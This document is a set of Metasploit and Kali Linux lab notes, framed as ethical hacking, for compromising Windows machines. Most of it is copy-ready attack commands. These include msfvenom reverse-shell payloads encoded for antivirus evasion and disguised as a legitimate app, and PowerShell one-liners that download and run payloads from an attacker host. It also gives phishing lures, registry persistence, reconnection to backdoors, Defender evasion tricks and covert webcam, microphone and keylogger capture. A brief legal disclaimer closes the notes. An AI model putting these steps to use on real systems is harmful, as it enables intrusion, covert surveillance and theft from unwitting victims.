# Ethical Hacking & Post-Exploitation Lab Notes

## Overview
This document summarizes the key techniques learned for ethical hacking and post-exploitation using Kali Linux and Metasploit against Windows targets. All techniques should only be used on systems you own or have explicit permission to test.

## Table of Contents
1. [Payload Generation](#payload-generation)
2. [Payload Delivery](#payload-delivery)
3. [Establishing Persistence](#establishing-persistence)
4. [Post-Exploitation Techniques](#post-exploitation-techniques)
5. [Troubleshooting Common Issues](#troubleshooting-common-issues)
6. [Reconnecting to Persistent Backdoors](#reconnecting-to-persistent-backdoors)

---

## Payload Generation

### Basic Payload Creation
```bash
# Generate standard meterpreter payload
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<YOUR_IP> LPORT=4444 -f exe -o payload.exe
```

### Advanced Obfuscation Techniques
```bash
# Multi-encoded payload with template (for AV evasion)
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<YOUR_IP> LPORT=4444 -f exe -e x86/shikata_ga_nai -i 10 -x /usr/share/windows-resources/binaries/plink.exe -k --smallest | msfvenom -a x64 --platform windows -e x64/zutto_dekiru -i 5 -f exe -o LegitimateApp.exe
```

### PowerShell Payload (Fileless Attack)
```bash
# Generate PowerShell payload
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<YOUR_IP> LPORT=4444 -f psh -o payload.ps1
```

---

## Payload Delivery

### Hosting Payloads
```bash
# Python HTTP server
python3 -m http.server 8080

# PHP server alternative
php -S 0.0.0.0:8080
```

### Social Engineering Lures
Effective pretexts for delivery:
- **IT Support**: "Urgent Windows Security Update Required"
- **Finance**: "Overdue Invoice - Password Protected"
- **Software**: "Game Crack/Software Keygen"

### Direct Execution Commands
```powershell
# PowerShell one-liner for download & execution
powershell -Command "Invoke-WebRequest -Uri 'http://<YOUR_IP>:8080/payload.exe' -OutFile '$env:TEMP\update.exe'; Start-Process '$env:TEMP\update.exe'"

# Alternative method
powershell -ExecutionPolicy Bypass -Command "Invoke-Expression (Invoke-WebRequest -Uri 'http://<YOUR_IP>:8080/payload.ps1' -UseBasicParsing).Content"
```

---

## Establishing Persistence

### Modern Persistence Method
```bash
# Background current session first (Ctrl+Z)
use exploit/windows/local/persistence
set SESSION 1
set LHOST <YOUR_IP>
set LPORT 4444
exploit -j
```

### Listener Setup
```bash
# Standard handler setup
use exploit/multi/handler
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set LHOST <YOUR_IP>
set LPORT 4444
exploit -j
```

---

## Post-Exploitation Techniques

### System Information Gathering
```meterpreter
sysinfo          # System information
getuid           # Current user context
getsystem        # Privilege escalation attempt
```

### Surveillance Commands
```meterpreter
screenshot       # Capture desktop screenshot
webcam_list      # List available webcams
webcam_snap      # Capture webcam image
webcam_stream    # Live webcam feed (close window to stop)
keyscan_start    # Start keylogger
keyscan_dump     # Dump captured keystrokes
keyscan_stop     # Stop keylogger
record_mic       # Record microphone audio
```

### File System Operations
```meterpreter
pwd              # Print working directory
ls               # List files
download <file>  # Download file from target
upload <file>    # Upload file to target
search -f *.txt  # Search for files
```

### System Control
```meterpreter
shell            # Drop to system command prompt
ps               # List running processes
migrate <PID>    # Migrate to another process
reboot           # Reboot target system
```

---

## Troubleshooting Common Issues

### Windows Defender Evasion
1. **Disable Real-time Protection** on target temporarily
2. **Add folder exclusions** for Downloads and Temp directories
3. **Use password-protected ZIP files** to avoid scanning
4. **Rename file extensions** (e.g., .jpg.exe)

### Connection Issues
```bash
# Check firewall settings on Kali
sudo ufw allow 8080
sudo ufw allow 4444

# For VMs: Use Bridged network mode
# Check IP address with: ip a
```

### Handler Not Receiving Connections
1. Verify payload and handler settings match exactly
2. Check for port conflicts
3. Confirm network connectivity between devices
4. Verify firewall isn't blocking connections

### Payload Detection
1. Use Veil-Evasion for better AV bypass: `sudo veil-evasion`
2. Try different encoders and iterations
3. Use custom templates from legitimate software
4. Consider PowerShell-based attacks instead of executables

---

## Reconnecting to Persistent Backdoors

### Prerequisite: Successful Persistence Installation
```bash
use exploit/windows/local/persistence
set SESSION 1
set LHOST <YOUR_IP>
set LPORT 4444
exploit -j
```

### Reconnection Process
1. **Start Kali & Metasploit:**
   ```bash
   msfconsole -q
   ```

2. **Set Up Matching Handler:**
   ```bash
   use exploit/multi/handler
   set PAYLOAD windows/x64/meterpreter/reverse_tcp
   set LHOST <YOUR_IP>
   set LPORT 4444
   exploit -j
   ```

3. **Wait for Target Activity:**
   - Target reboot
   - User login
   - Scheduled interval trigger

4. **Receive New Session:**
   ```
   [*] Meterpreter session 1 opened (<YOUR_IP>:4444 -> target_ip:port)
   ```

5. **Interact with Session:**
   ```bash
   sessions -i 1
   ```

### Troubleshooting Reconnection
- Verify handler LHOST/LPORT match persistence settings
- Check firewall rules: `sudo ufw allow 4444`
- Ensure target machine is powered on and connected
- Confirm network connectivity

---

## Important Notes

### Legal and Ethical Considerations
- ✓ Only test on systems you own
- ✓ Get explicit written permission for any testing
- ✓ Understand your local laws regarding security testing
- ✓ Use these skills for defensive security purposes

### Best Practices
1. Always use separate ports for different activities
2. Document your steps for reproducibility
3. Clean up persistence mechanisms after testing
4. Keep your Kali Linux and tools updated
5. Use virtual machines for safe testing environments

### Persistence Cleanup
To remove persistence mechanisms:
1. Check Metasploit logs for created files and registry keys
2. Manually remove payload files from %TEMP% or %APPDATA%
3. Remove registry keys from:
   - `HKCU\Software\Microsoft\Windows\CurrentVersion\Run`
   - `HKLM\Software\Microsoft\Windows\CurrentVersion\Run`

---

## Lab Setup Recommendations

### Target Machine Preparation
- Use Windows 10/11 VM for testing
- Disable Windows Defender temporarily for learning
- Create system restore points before testing
- Use snapshots for easy recovery

### Kali Linux Setup
- Use Bridged network mode for VMs
- Maintain updated Metasploit framework: `msfupdate`
- Install additional tools: `sudo apt install veil-evasion windows-binaries`
- Use static IP or note your IP after each reboot: `ip a`

### How to Find Your IP
```bash
# Find your Kali Linux IP address
ip a

# Look for your main network interface (eth0 or wlan0)
# and note the IPv4 address (e.g., 192.168.1.15)
```

*Replace `<YOUR_IP>` with your actual Kali Linux IP address in all commands.*

*This document is for educational purposes only. Always practice ethical hacking principles.*
